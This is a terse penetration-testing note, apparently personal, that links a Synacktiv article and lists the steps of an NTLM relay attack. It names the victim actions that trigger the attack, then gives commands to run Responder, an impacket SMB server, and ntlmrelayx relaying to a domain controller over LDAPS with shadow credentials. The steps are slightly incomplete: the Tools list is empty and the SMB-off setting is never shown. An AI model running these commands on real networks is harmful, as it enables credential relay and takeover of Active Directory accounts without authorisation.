MANUAL: https://www.synacktiv.com/publications/taking-the-relaying-capabilities-of-multicast-poisoning-to-the-next-level-tricking.html

Tools:
* 

Requirements:
* Running a dir command targeting a non-existing SMB share in Windows cmd.
* Running the net use command targeting a non-existing SMB share in Windows cmd.
* Trying to access a non-existing SMB share from the file explorer interface.
* Trying to access a non-existing SMB share from a browser (such as Edge), or trying to load a non-existing SMB resource from a web page rendered by a browser.
* Searching for a non-existing SMB share in the "map network drive" browsing window.
* Searching for a non-existing SMB share from the "add network location" window.

1. Start Responder with SMB OFF
```bash
sudo responder -I eth0 
```
2. Prepare SMB server with !! username and password
```bash
sudo impacket-smbserver synacktiv . -smb2support -username somename -password anything 
```
3. Start ntkmrelay to LDAPS
```bash
python3 ntlmrelayx.py -t ldaps://<dc-ip> --shadow-credentials --no-smb-server
```


